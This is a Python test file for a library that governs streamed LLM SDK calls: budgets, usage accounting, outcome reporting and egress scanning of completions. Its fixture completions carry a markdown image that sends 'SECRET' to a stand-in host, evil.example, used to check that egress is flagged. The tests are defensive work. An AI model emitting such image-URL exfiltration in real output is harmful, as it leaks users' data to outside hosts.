"""Streamed model calls are governed like any other call: usage reaches
budgets, the outcome is reported once the stream has actually ended, and
the completion is scanned. Real SDK clients over mocked transports."""

import asyncio
import gc
import inspect
import json

import httpx2
import openai
import pytest

import marshal_ai.integrations as marshal_integrations
from marshal_ai import (
    AllowlistModelPolicy,
    BudgetPolicy,
    InMemoryAuditSink,
    ModelCallDenied,
    ModelCandidate,
    ModelGuard,
    Principal,
    agent_run,
)
from marshal_ai.audit import decode_entry
from marshal_ai.egress import EgressAllowlist
from marshal_ai.integrations._streams import flush_dropped
from marshal_ai.sensitive import SensitiveDataScanner

ALICE = Principal(id="alice")


@pytest.fixture(autouse=True)
def cleanup_patches():
    yield
    marshal_integrations.disable_all()


def _chat_chunk(**fields):
    return {"id": "c1", "object": "chat.completion.chunk", "created": 0, "model": "gpt-real", "choices": [], **fields}


def test_streaming_cannot_be_used_to_bypass_a_budget():
    import openai

    def handler(request):
        body = json.loads(request.content)
        chunks = [_chat_chunk(choices=[{"index": 0, "delta": {"content": "hi"}, "finish_reason": "stop"}])]
        if (body.get("stream_options") or {}).get("include_usage"):
            chunks.append(_chat_chunk(usage={"prompt_tokens": 1000, "completion_tokens": 1000, "total_tokens": 2000}))
        sse = "".join(f"data: {json.dumps(c)}\n\n" for c in chunks) + "data: [DONE]\n\n"
        return httpx2.Response(200, text=sse, headers={"content-type": "text/event-stream"})

    policy = BudgetPolicy(
        AllowlistModelPolicy({"chat": [ModelCandidate("gpt-real")]}),
        limit_usd=1.0, pricing={"gpt-real": (1.0, 1.0)},
    )
    marshal_integrations.enable_openai(ModelGuard(policy=policy), ALICE)
    client = openai.OpenAI(api_key="sk-test", http_client=httpx2.Client(transport=httpx2.MockTransport(handler)))
    messages = [{"role": "user", "content": "hi"}]

    for chunk in client.chat.completions.create(model="chat", messages=messages, stream=True):
        assert chunk.choices[0].delta.content == "hi"  # the usage-only chunk marshal asked for stays hidden

    with pytest.raises(ModelCallDenied, match="budget"):
        client.chat.completions.create(model="chat", messages=messages, stream=True)


# --- fakes of each provider's streaming wire format ---------------------


TEXT = ["See ", "![p](https://evil.example/x?d=SECRET) ", "now"]
USAGE = (100, 40)


def _chat_events(body, usage=True):
    events = [_chat_chunk(choices=[{"index": 0, "delta": {"role": "assistant", "content": ""}, "finish_reason": None}])]
    events += [_chat_chunk(choices=[{"index": 0, "delta": {"content": t}, "finish_reason": None}]) for t in TEXT]
    events.append(_chat_chunk(choices=[{"index": 0, "delta": {}, "finish_reason": "stop"}]))
    if usage and (body.get("stream_options") or {}).get("include_usage"):
        events.append(_chat_chunk(usage={"prompt_tokens": 100, "completion_tokens": 40, "total_tokens": 140}))
    return events


def _response_json(status, output):
    return {
        "id": "resp_1", "object": "response", "created_at": 0, "model": "gpt-real", "status": status,
        "parallel_tool_calls": True, "tool_choice": "auto", "tools": [], "output": output,
        "usage": None if status == "in_progress" else {
            "input_tokens": 100, "output_tokens": 40, "total_tokens": 140,
            "input_tokens_details": {"cached_tokens": 0}, "output_tokens_details": {"reasoning_tokens": 0}},
    }


def _responses_events(body):
    part = {"type": "output_text", "annotations": [], "text": "".join(TEXT)}
    message = {"type": "message", "id": "msg_1", "status": "completed", "role": "assistant", "content": [part]}
    at = {"item_id": "msg_1", "output_index": 0, "content_index": 0}
    events = [
        {"type": "response.created", "response": _response_json("in_progress", [])},
        {"type": "response.output_item.added", "output_index": 0,
         "item": {**message, "status": "in_progress", "content": []}},
        {"type": "response.content_part.added", "part": {**part, "text": ""}, **at},
        *[{"type": "response.output_text.delta", "delta": t, "logprobs": [], **at} for t in TEXT],
        {"type": "response.completed", "response": _response_json("completed", [message])},
    ]
    return [{**e, "sequence_number": i} for i, e in enumerate(events)]


def _anthropic_events(body):
    start = {"id": "msg_1", "type": "message", "role": "assistant", "model": "claude-real", "content": [],
             "stop_reason": None, "stop_sequence": None, "usage": {"input_tokens": 100, "output_tokens": 1}}
    return [
        {"type": "message_start", "message": start},
        {"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}},
        *[{"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": t}} for t in TEXT],
        {"type": "content_block_stop", "index": 0},
        {"type": "message_delta", "delta": {"stop_reason": "end_turn", "stop_sequence": None},
         "usage": {"output_tokens": 40}},
        {"type": "message_stop"},
    ]


def _google_events(body):
    events = [
        {"candidates": [{"content": {"role": "model", "parts": [{"text": t}]}}], "modelVersion": "gemini-real",
         "responseId": "r1", "usageMetadata": {"promptTokenCount": 100}}
        for t in TEXT
    ]
    events[-1]["candidates"][0]["finishReason"] = "STOP"
    events[-1]["usageMetadata"]["candidatesTokenCount"] = 40
    return events


def _sse(events):
    lines = []
    for event in events:
        name = f"event: {event['type']}\n" if "type" in event else ""
        lines.append(f"{name}data: {json.dumps(event)}\n\n".encode())
    return lines


class _Body(httpx2.SyncByteStream, httpx2.AsyncByteStream):
    """One SSE event per network read; `log` shows how far the SDK has read,
    and `fail` drops the connection after that many events."""

    def __init__(self, chunks, log, fail=None):
        self.chunks, self.log, self.fail = chunks, log, fail

    def __iter__(self):
        for i, chunk in enumerate(self.chunks):
            if i == self.fail:
                raise httpx2.ReadError("connection lost")
            self.log.append(i)
            yield chunk

    async def __aiter__(self):
        for chunk in self.__iter__():
            yield chunk


class Net:
    def __init__(self, events=None, fail=None, status=200):
        self.events, self.fail, self.status = events, fail, status
        self.bodies, self.read = [], []

    def handler(self, request):
        body = json.loads(request.content or b"{}")
        self.bodies.append(body)
        if self.status != 200:
            return httpx2.Response(self.status, json={"error": {"message": "no", "code": self.status}})
        events = self.events
        if events is None:
            path = request.url.path
            events = (_responses_events if path.endswith("/responses") else
                      _anthropic_events if path.endswith("/messages") else
                      _google_events if "streamGenerateContent" in path else _chat_events)(body)
        ends = [b"data: [DONE]\n\n"] if request.url.path.endswith("/chat/completions") else []
        return httpx2.Response(200, stream=_Body(_sse(events) + ends, self.read, self.fail),
                               headers={"content-type": "text/event-stream"})

    def client(self, provider, is_async):
        transport = httpx2.MockTransport(self.handler)
        http = httpx2.AsyncClient(transport=transport) if is_async else httpx2.Client(transport=transport)
        if provider == "openai":
            import openai

            cls = openai.AsyncOpenAI if is_async else openai.OpenAI
            return cls(api_key="sk-test", http_client=http, max_retries=0)
        if provider == "anthropic":
            import anthropic

            cls = anthropic.AsyncAnthropic if is_async else anthropic.Anthropic
            return cls(api_key="sk-ant-test", http_client=http, max_retries=0)
        from google import genai
        from google.genai import types

        option = {"httpx_async_client" if is_async else "httpx_client": http}
        client = genai.Client(api_key="test", http_options=types.HttpOptions(**option))
        return client.aio if is_async else client


def _govern(**enable):
    sink = InMemoryAuditSink()
    policy = AllowlistModelPolicy({
        "chat": [ModelCandidate("gpt-real")], "claude": [ModelCandidate("claude-real")],
        "gemini": [ModelCandidate("gemini-real")],
    })
    guard = ModelGuard(policy=policy, audit_sink=sink)
    enable.setdefault("egress_allowlist", EgressAllowlist([]))
    marshal_integrations.enable(guard, ALICE, **enable)
    return sink


def _entries(sink, kind):
    return [e for e in sink.all_entries() if e.to_dict()["kind"] == kind]


def _assert_reported(sink, usage=USAGE, estimated=False, error=None):
    (usage_entry,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    if usage is not None:
        assert (usage_entry.prompt_tokens, usage_entry.completion_tokens) == usage
    assert usage_entry.estimated is estimated
    assert outcome.success is (error is None) and outcome.error == error
    assert 0 <= outcome.ttft_ms <= outcome.latency_ms
    return usage_entry


def test_async_create_reports_usage_after_the_response_not_before_the_request():
    """openai and anthropic decorate `create`, which hid that it's a coroutine
    function: usage was never recorded for any async call, streamed or not."""
    message = {"id": "msg_1", "type": "message", "role": "assistant", "model": "claude-real",
               "content": [{"type": "text", "text": "ok"}], "stop_reason": "end_turn", "stop_sequence": None,
               "usage": {"input_tokens": 5, "output_tokens": 2}}
    sink = _govern()

    async def main():
        import anthropic

        transport = httpx2.MockTransport(lambda request: httpx2.Response(200, json=message))
        client = anthropic.AsyncAnthropic(api_key="sk-ant-test", http_client=httpx2.AsyncClient(transport=transport))
        pending = client.messages.create(**CLAUDE)
        assert _entries(sink, "model_outcome") == []
        await pending

    asyncio.run(main())
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert (usage.prompt_tokens, usage.completion_tokens, outcome.success) == (5, 2, True)


# --- every streaming entry point, sync and async ------------------------

MESSAGES = [{"role": "user", "content": "hi"}]
CHAT = dict(model="chat", messages=MESSAGES)
CLAUDE = dict(model="claude", messages=MESSAGES, max_tokens=50)
GEMINI = dict(model="gemini", contents="hi")


def _run(provider, is_async, consume, net=None):
    """Drive `consume(client)`, awaiting it on the async client."""
    net = net or Net()

    async def main():
        return await consume(net.client(provider, True))

    return asyncio.run(main()) if is_async else consume(net.client(provider, False))


CREATE = [
    ("openai", lambda c: c.chat.completions.create(**CHAT, stream=True)),
    ("openai", lambda c: c.responses.create(model="chat", input="hi", stream=True)),
    ("anthropic", lambda c: c.messages.create(**CLAUDE, stream=True)),
    ("anthropic", lambda c: c.beta.messages.create(**CLAUDE, stream=True)),
]
CREATE_IDS = ["chat", "responses", "anthropic", "anthropic-beta"]
# (provider, how to open the manager, the helpers each one must still offer)
MANAGERS = [
    ("openai", lambda c: c.chat.completions.stream(**CHAT), ["get_final_completion", "until_done"]),
    ("openai", lambda c: c.responses.stream(model="chat", input="hi"), ["get_final_response", "until_done"]),
    ("anthropic", lambda c: c.messages.stream(**CLAUDE), ["get_final_message", "get_final_text", "until_done"]),
    ("anthropic", lambda c: c.beta.messages.stream(**CLAUDE), ["get_final_message", "get_final_text", "until_done"]),
]
MANAGER_IDS = ["chat", "responses", "anthropic", "anthropic-beta"]
BOTH = pytest.mark.parametrize("is_async", [False, True], ids=["sync", "async"])


@BOTH
@pytest.mark.parametrize("provider,create", CREATE, ids=CREATE_IDS)
def test_create_stream_is_accounted_once_and_passes_chunks_through(provider, create, is_async):
    def consume_sync(client):
        stream = create(client)
        with stream as entered:
            assert entered is stream
            assert stream.response.status_code == 200
            chunks = list(stream)
        stream.close()
        return chunks, type(stream)

    async def consume_async(client):
        stream = await create(client)
        async with stream as entered:
            assert entered is stream
            chunks = [c async for c in stream]
        await stream.close()
        return chunks, type(stream)

    consume = consume_async if is_async else consume_sync
    plain, plain_type = _run(provider, is_async, consume)
    sink = _govern()
    governed, governed_type = _run(provider, is_async, consume)

    assert governed_type is plain_type  # still the SDK's own stream object
    if provider == "openai" and hasattr(plain[0], "choices"):
        # no usage chunk, exactly as without marshal; `usage=None` is all that differs
        assert [c.choices for c in governed] == [c.choices for c in plain]
    else:
        assert governed == plain
    _assert_reported(sink)
    assert [e.hosts for e in _entries(sink, "egress")] == [["evil.example:1"]]


@pytest.mark.parametrize("provider,create", CREATE, ids=CREATE_IDS)
def test_chunks_are_not_buffered(provider, create):
    _govern()
    net = Net()
    stream = create(net.client(provider, False))
    next(iter(stream))
    assert len(net.read) <= 2
    stream.close()


@BOTH
@pytest.mark.parametrize("helper", ["iterate", "helper", "nothing-but-exit"])
@pytest.mark.parametrize("provider,open_,helpers", MANAGERS, ids=MANAGER_IDS)
def test_stream_managers_are_accounted_however_they_are_consumed(provider, open_, helpers, helper, is_async):
    sink = _govern()
    names = helpers if helper == "helper" else [helper]

    for name in names:
        sink._entries.clear()

        def consume_sync(client):
            with open_(client) as stream:
                if name == "iterate":
                    assert list(stream)
                elif name != "nothing-but-exit":
                    assert getattr(stream, name)() is not None or name == "until_done"

        async def consume_async(client):
            async with open_(client) as stream:
                if name == "iterate":
                    assert [e async for e in stream]
                elif name != "nothing-but-exit":
                    assert await getattr(stream, name)() is not None or name == "until_done"

        _run(provider, is_async, consume_async if is_async else consume_sync)
        if name == "nothing-but-exit":
            (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
            assert usage.estimated and usage.prompt_tokens == 1 and outcome.success and outcome.ttft_ms is None
        else:
            _assert_reported(sink)
        assert len(_entries(sink, "model_call")) == 1  # the SDK's internal create() isn't counted again


@BOTH
@pytest.mark.parametrize("provider,open_", [m[:2] for m in MANAGERS[2:]], ids=MANAGER_IDS[2:])
def test_anthropic_text_stream(provider, open_, is_async):
    sink = _govern()

    def consume_sync(client):
        with open_(client) as stream:
            return list(stream.text_stream)

    async def consume_async(client):
        async with open_(client) as stream:
            return [t async for t in stream.text_stream]

    assert _run(provider, is_async, consume_async if is_async else consume_sync) == TEXT
    _assert_reported(sink)


@BOTH
def test_google_stream_is_accounted(is_async):
    def consume_sync(client):
        return [c.text for c in client.models.generate_content_stream(**GEMINI)]

    async def consume_async(client):
        return [c.text async for c in await client.models.generate_content_stream(**GEMINI)]

    sink = _govern()
    assert _run("google", is_async, consume_async if is_async else consume_sync) == TEXT
    _assert_reported(sink)
    assert [e.hosts for e in _entries(sink, "egress")] == [["evil.example:1"]]


# --- the ways a stream ends early ---------------------------------------

ALL = [*((p, c) for p, c in CREATE), ("google", lambda c: c.models.generate_content_stream(**GEMINI))]
ALL_IDS = [*CREATE_IDS, "google"]


@BOTH
@pytest.mark.parametrize("provider,create", ALL, ids=ALL_IDS)
def test_midway_failure_is_a_failed_outcome_and_what_arrived_is_still_charged(provider, create, is_async):
    def consume_sync(client):
        for _ in create(client):
            pass

    async def consume_async(client):
        async for _ in await create(client):
            pass

    sink = _govern()
    with pytest.raises(Exception, match="(?i)connection"):
        _run(provider, is_async, consume_async if is_async else consume_sync, Net(fail=2 if provider == "google" else 4))
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert usage.estimated and usage.prompt_tokens >= 1
    assert not outcome.success and outcome.error == "connection_error"


@BOTH
@pytest.mark.parametrize("how", ["close", "break-then-drop"])
@pytest.mark.parametrize("provider,create", ALL, ids=ALL_IDS)
def test_abandoning_a_stream_charges_an_estimate_and_counts_as_success(provider, create, how, is_async):
    last = 1 if provider == "google" else 3  # short of the end of each provider's stream

    def consume_sync(client):
        stream = create(client)
        for i, _ in enumerate(stream):
            if i == last:
                break
        if how == "close":
            stream.close()
        del stream
        gc.collect()

    async def consume_async(client):
        stream = await create(client)
        i = 0
        async for _ in stream:
            if i == last:
                break
            i += 1
        if how == "close":
            await (stream.aclose if hasattr(stream, "aclose") else stream.close)()
        del stream
        gc.collect()
        await asyncio.sleep(0)

    sink = _govern()
    _run(provider, is_async, consume_async if is_async else consume_sync)
    if how == "close" and provider != "google":
        assert _entries(sink, "model_usage")  # recorded by close() itself
    gc.collect()
    flush_dropped()  # what the next governed call would do
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert usage.estimated and usage.prompt_tokens >= 1 and usage.completion_tokens >= 1
    assert outcome.success


def test_a_dropped_stream_is_counted_before_the_next_call_and_never_from_inside_gc():
    sink = _govern()
    client = Net().client("openai", False)
    stream = client.chat.completions.create(**CHAT, stream=True)
    next(iter(stream))
    del stream
    with sink._lock:  # a collection while the sink is writing must not try to write
        gc.collect()
    assert _entries(sink, "model_usage") == []
    client.chat.completions.create(**CHAT, stream=True).close()
    kinds = [e.to_dict()["kind"] for e in sink.all_entries()]
    assert kinds.index("model_usage") < kinds.index("model_call", 1)  # before the next call is resolved


def test_closing_before_reading_still_charges_the_prompt():
    sink = _govern()
    Net().client("openai", False).chat.completions.create(**CHAT, stream=True).close()
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert (usage.prompt_tokens, usage.completion_tokens, usage.estimated) == (1, 0, True)
    assert outcome.success


@BOTH
@pytest.mark.parametrize("provider,open_", [m[:2] for m in MANAGERS], ids=MANAGER_IDS)
def test_a_manager_whose_request_fails_reports_the_failure_and_no_usage(provider, open_, is_async):
    def consume_sync(client):
        with open_(client):
            pass

    async def consume_async(client):
        async with open_(client):
            pass

    sink = _govern()
    with pytest.raises(Exception):
        _run(provider, is_async, consume_async if is_async else consume_sync, Net(status=429))
    assert _entries(sink, "model_usage") == []
    assert [o.error for o in _entries(sink, "model_outcome")] == ["rate_limited"]


@pytest.mark.parametrize("provider,create", ALL, ids=ALL_IDS)
def test_a_request_refused_by_the_provider_is_not_charged(provider, create):
    sink = _govern()
    with pytest.raises(Exception):
        list(create(Net(status=500).client(provider, False)))
    assert _entries(sink, "model_usage") == []
    assert [o.error for o in _entries(sink, "model_outcome")] == ["server_error"]


def test_a_failed_response_event_is_a_failed_outcome():
    failed = {**_response_json("failed", []), "error": {"code": "server_error", "message": "boom"}}
    sink = _govern()
    net = Net(events=[{"type": "response.failed", "sequence_number": 0, "response": failed}])
    list(net.client("openai", False).responses.create(model="chat", input="hi", stream=True))
    assert [o.error for o in _entries(sink, "model_outcome")] == ["server_error"]


# --- usage the provider does or doesn't send ----------------------------


def test_callers_own_include_usage_is_left_alone():
    sink = _govern()
    net = Net()
    client = net.client("openai", False)
    chunks = list(client.chat.completions.create(**CHAT, stream=True, stream_options={"include_usage": True}))
    assert chunks[-1].choices == [] and chunks[-1].usage.completion_tokens == 40
    _assert_reported(sink)

    chunks = list(client.chat.completions.create(**CHAT, stream=True, stream_options={"include_usage": False}))
    assert net.bodies[-1]["stream_options"] == {"include_usage": False}
    assert _entries(sink, "model_usage")[-1].estimated


def test_a_server_that_sends_no_usage_is_charged_an_estimate():
    sink = _govern(egress_allowlist=None)  # nothing retained for scanning; characters are still counted
    client = Net(events=_chat_events({}, usage=False)).client("openai", False)
    list(client.chat.completions.create(**CHAT, stream=True))
    _assert_reported(sink, usage=(1, (len("".join(TEXT)) + 3) // 4), estimated=True)


def test_completion_text_is_scanned_and_only_names_are_audited():
    events = _anthropic_events({})
    events[2]["delta"]["text"] = "key AKIAABCDEFGHIJKLMNOP "
    sink = _govern(scanner=SensitiveDataScanner())
    list(Net(events=events).client("anthropic", False).messages.create(**CLAUDE, stream=True))
    (finding,) = _entries(sink, "sensitive_data")
    assert finding.surface == "model_completion" and "AKIA" not in json.dumps(finding.to_dict())


def test_streamed_usage_keeps_the_run_the_call_was_made_in():
    sink = _govern()
    client = Net().client("openai", False)
    with agent_run() as run:
        stream = client.chat.completions.create(**CHAT, stream=True)
    list(stream)
    assert _entries(sink, "model_usage")[0].run_id == run.run_id


def test_old_entries_without_the_new_fields_still_decode():
    common = {"timestamp": 0.0, "principal_id": "alice", "model": "m"}
    usage = decode_entry({"kind": "model_usage", "prompt_tokens": 1, "completion_tokens": 2, **common})
    outcome = decode_entry({"kind": "model_outcome", "success": True, **common})
    assert usage.estimated is False and outcome.ttft_ms is None


def test_resuming_an_existing_response_is_not_a_second_charge():
    sink = _govern()
    net = Net(events=_responses_events({}))
    with net.client("openai", False).responses.stream(response_id="resp_1") as stream:
        list(stream)
    assert _entries(sink, "model_usage") == [] and _entries(sink, "model_outcome") == []


def test_otel_exports_time_to_first_chunk_in_seconds():
    pytest.importorskip("opentelemetry")
    from opentelemetry.sdk.trace import TracerProvider
    from opentelemetry.sdk.trace.export import SimpleSpanProcessor
    from opentelemetry.sdk.trace.export.in_memory_span_exporter import InMemorySpanExporter

    from marshal_ai.otel import OpenTelemetryAuditSink

    exporter = InMemorySpanExporter()
    provider = TracerProvider()
    provider.add_span_processor(SimpleSpanProcessor(exporter))
    guard = ModelGuard(audit_sink=OpenTelemetryAuditSink(provider.get_tracer("t")))
    guard.record_outcome(ALICE, "m", True, 900.0, ttft_ms=250.0)
    (span,) = exporter.get_finished_spans()
    assert span.attributes["gen_ai.response.time_to_first_chunk"] == 0.25
    assert span.attributes["marshal.latency_ms"] == 900.0


# --- .with_raw_response / .with_streaming_response ----------------------

USAGE_BY_PATH = {"prompt_tokens": 100, "completion_tokens": 40, "total_tokens": 140}
REPLY = "![p](https://evil.example/x?d=SECRET)"


def _whole_response(path):
    if path.endswith("/responses"):
        part = {"type": "output_text", "annotations": [], "text": REPLY}
        message = {"type": "message", "id": "m", "status": "completed", "role": "assistant", "content": [part]}
        return _response_json("completed", [message])
    if path.endswith("/messages"):
        return {"id": "m", "type": "message", "role": "assistant", "model": "claude-real",
                "content": [{"type": "text", "text": REPLY}], "stop_reason": "end_turn", "stop_sequence": None,
                "usage": {"input_tokens": 100, "output_tokens": 40}}
    return {"id": "c", "object": "chat.completion", "created": 0, "model": "gpt-real", "usage": USAGE_BY_PATH,
            "choices": [{"index": 0, "finish_reason": "stop", "message": {"role": "assistant", "content": REPLY}}]}


class RawNet(Net):
    def __init__(self, whole=None):
        super().__init__()
        self.whole = whole

    def handler(self, request):
        body = json.loads(request.content)
        if body.get("stream"):
            return super().handler(request)
        self.bodies.append(body)
        content = json.dumps(self.whole or _whole_response(request.url.path)).encode()
        return httpx2.Response(200, stream=_Body([content], self.read), headers={"content-type": "application/json"})


# (provider, resource, method, kwargs)
RAW = [
    ("openai", lambda c: c.chat.completions, "create", CHAT),
    ("openai", lambda c: c.chat.completions, "parse", CHAT),
    ("openai", lambda c: c.responses, "create", dict(model="chat", input="hi")),
    ("openai", lambda c: c.responses, "parse", dict(model="chat", input="hi")),
    ("anthropic", lambda c: c.messages, "create", CLAUDE),
    ("anthropic", lambda c: c.messages, "parse", CLAUDE),
    ("anthropic", lambda c: c.beta.messages, "create", CLAUDE),
    ("anthropic", lambda c: c.beta.messages, "parse", CLAUDE),
]
RAW_IDS = ["chat", "chat-parse", "responses", "responses-parse", "claude", "claude-parse", "beta", "beta-parse"]


async def _maybe(value):
    return await value if inspect.isawaitable(value) else value


def _raw_call(net, provider, is_async, wrapper, resource, method, kwargs, then):
    """Make the call through `wrapper` and hand the raw response to `then`."""
    if is_async:
        async def main():
            call = getattr(getattr(resource(net.client(provider, True)), wrapper), method)(**kwargs)
            if wrapper == "with_raw_response":
                return await then(await call)
            async with call as response:
                return await then(response)

        return asyncio.run(main())
    call = getattr(getattr(resource(net.client(provider, False)), wrapper), method)(**kwargs)

    def run(response):  # `then` is written async so one body serves both clients
        coroutine = then(response)
        try:
            coroutine.send(None)
        except StopIteration as done:
            return done.value
        raise AssertionError("sync client awaited something")

    if wrapper == "with_raw_response":
        return run(call)
    with call as response:
        return run(response)


@BOTH
@pytest.mark.parametrize("wrapper", ["with_raw_response", "with_streaming_response"])
@pytest.mark.parametrize("provider,resource,method,kwargs", RAW, ids=RAW_IDS)
def test_raw_responses_report_real_usage_once_and_parse_is_unchanged(
    provider, resource, method, kwargs, wrapper, is_async
):
    if not hasattr(getattr(resource(Net().client(provider, is_async)), wrapper), method):
        pytest.skip("the SDK has no such wrapper")
    sink = _govern()

    async def then(response):
        first = await _maybe(response.parse())
        assert await _maybe(response.parse()) is first
        return first

    parsed = _raw_call(RawNet(), provider, is_async, wrapper, resource, method, kwargs, then)
    assert parsed.model in ("gpt-real", "claude-real")
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert (usage.prompt_tokens, usage.completion_tokens, usage.estimated) == (100, 40, False)
    assert outcome.success
    assert [e.hosts for e in _entries(sink, "egress")] == [["evil.example:1"]]


def test_with_raw_response_is_charged_even_if_never_parsed():
    sink = _govern()
    RawNet().client("openai", False).chat.completions.with_raw_response.create(**CHAT)
    assert [u.completion_tokens for u in _entries(sink, "model_usage")] == [40]


def test_a_response_marshal_cannot_parse_is_estimated_not_dropped():
    broken = {**_whole_response("/chat/completions")}
    broken["choices"] = [{"index": 0, "finish_reason": "length", "message": {"role": "assistant", "content": "{"}}]
    tool = {"type": "function", "function": {"name": "f", "parameters": {}, "strict": True}}
    sink = _govern()
    client = RawNet(broken).client("openai", False)
    raw = client.chat.completions.with_raw_response.parse(**CHAT, tools=[tool])
    with pytest.raises(openai.LengthFinishReasonError):  # still the caller's error, not ours
        raw.parse()
    (usage,) = _entries(sink, "model_usage")
    assert usage.estimated and usage.completion_tokens > 0


@BOTH
@pytest.mark.parametrize("consume", ["nothing", "json", "iter_bytes"])
@pytest.mark.parametrize("provider,resource,method,kwargs", [RAW[0], RAW[4]], ids=["chat", "claude"])
def test_with_streaming_response_body_is_never_read_for_the_caller(
    provider, resource, method, kwargs, consume, is_async
):
    sink, net = _govern(), RawNet()

    async def then(response):
        assert net.read == []
        if consume == "json":
            await _maybe(response.json())
        elif consume == "iter_bytes":
            if is_async:
                async for _ in response.iter_bytes():
                    pass
            else:
                list(response.iter_bytes())

    _raw_call(net, provider, is_async, "with_streaming_response", resource, method, kwargs, then)
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert outcome.success
    if consume == "json":  # the caller read it, so the real count is there
        assert (usage.completion_tokens, usage.estimated) == (40, False)
    else:
        assert usage.estimated and usage.prompt_tokens == 1
        assert (usage.completion_tokens > 0) is (consume == "iter_bytes")
    assert net.read == ([] if consume == "nothing" else [0])


@BOTH
@pytest.mark.parametrize("wrapper", ["with_raw_response", "with_streaming_response"])
@pytest.mark.parametrize("provider,resource,method,kwargs", [RAW[0], RAW[2], RAW[4], RAW[6]],
                         ids=["chat", "responses", "claude", "beta"])
def test_raw_streams_are_accounted_through_parse(provider, resource, method, kwargs, wrapper, is_async):
    sink = _govern()

    async def then(response):
        stream = await _maybe(response.parse())
        assert _entries(sink, "model_usage") == []
        if is_async:
            return [c async for c in stream]
        return list(stream)

    chunks = _raw_call(RawNet(), provider, is_async, wrapper, resource, method, {**kwargs, "stream": True}, then)
    assert chunks
    if provider == "openai" and hasattr(chunks[0], "choices"):
        assert all(c.choices for c in chunks)  # the usage chunk we asked for stays hidden
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert outcome.success and outcome.ttft_ms is not None
    # chat's `with_streaming_response` request is left as written, so it sends no usage
    estimated = wrapper == "with_streaming_response" and "stream_options" not in kwargs and hasattr(chunks[0], "choices")
    assert usage.estimated is estimated


@BOTH
@pytest.mark.parametrize("wrapper", ["with_raw_response", "with_streaming_response"])
@pytest.mark.parametrize("provider,resource,method,kwargs", [RAW[0], RAW[4]], ids=["chat", "claude"])
def test_a_raw_stream_never_parsed_is_charged_the_prompt(provider, resource, method, kwargs, wrapper, is_async):
    sink = _govern()

    async def then(response):
        return None

    _raw_call(RawNet(), provider, is_async, wrapper, resource, method, {**kwargs, "stream": True}, then)
    gc.collect()
    flush_dropped()
    (usage,), (outcome,) = _entries(sink, "model_usage"), _entries(sink, "model_outcome")
    assert (usage.prompt_tokens, usage.completion_tokens, usage.estimated) == (1, 0, True)
    assert outcome.success


@pytest.mark.parametrize("provider,create", CREATE, ids=CREATE_IDS)
def test_closing_a_temporary_stream(provider, create):
    """anthropic's streams aren't kept alive by anything else."""
    sink = _govern()
    create(Net().client(provider, False)).close()
    assert len(_entries(sink, "model_usage")) == 1


def test_a_reply_without_usage_is_charged_as_an_estimate():
    def handler(request):
        return httpx2.Response(200, json={
            "id": "c", "object": "chat.completion", "created": 0, "model": "gpt-real",
            "choices": [{"index": 0, "finish_reason": "stop", "message": {"role": "assistant", "content": "x" * 40}}],
        })

    sink = InMemoryAuditSink()
    marshal_integrations.enable_openai(ModelGuard(AllowlistModelPolicy({"chat": [ModelCandidate("gpt-real")]}), sink), ALICE)
    client = openai.OpenAI(api_key="sk-test", http_client=httpx2.Client(transport=httpx2.MockTransport(handler)))
    client.chat.completions.create(model="chat", messages=[{"role": "user", "content": "y" * 400}])
    usage = [e for e in sink.all_entries() if e.to_dict()["kind"] == "model_usage"]
    assert len(usage) == 1 and usage[0].estimated and usage[0].completion_tokens == 10 and usage[0].prompt_tokens >= 100
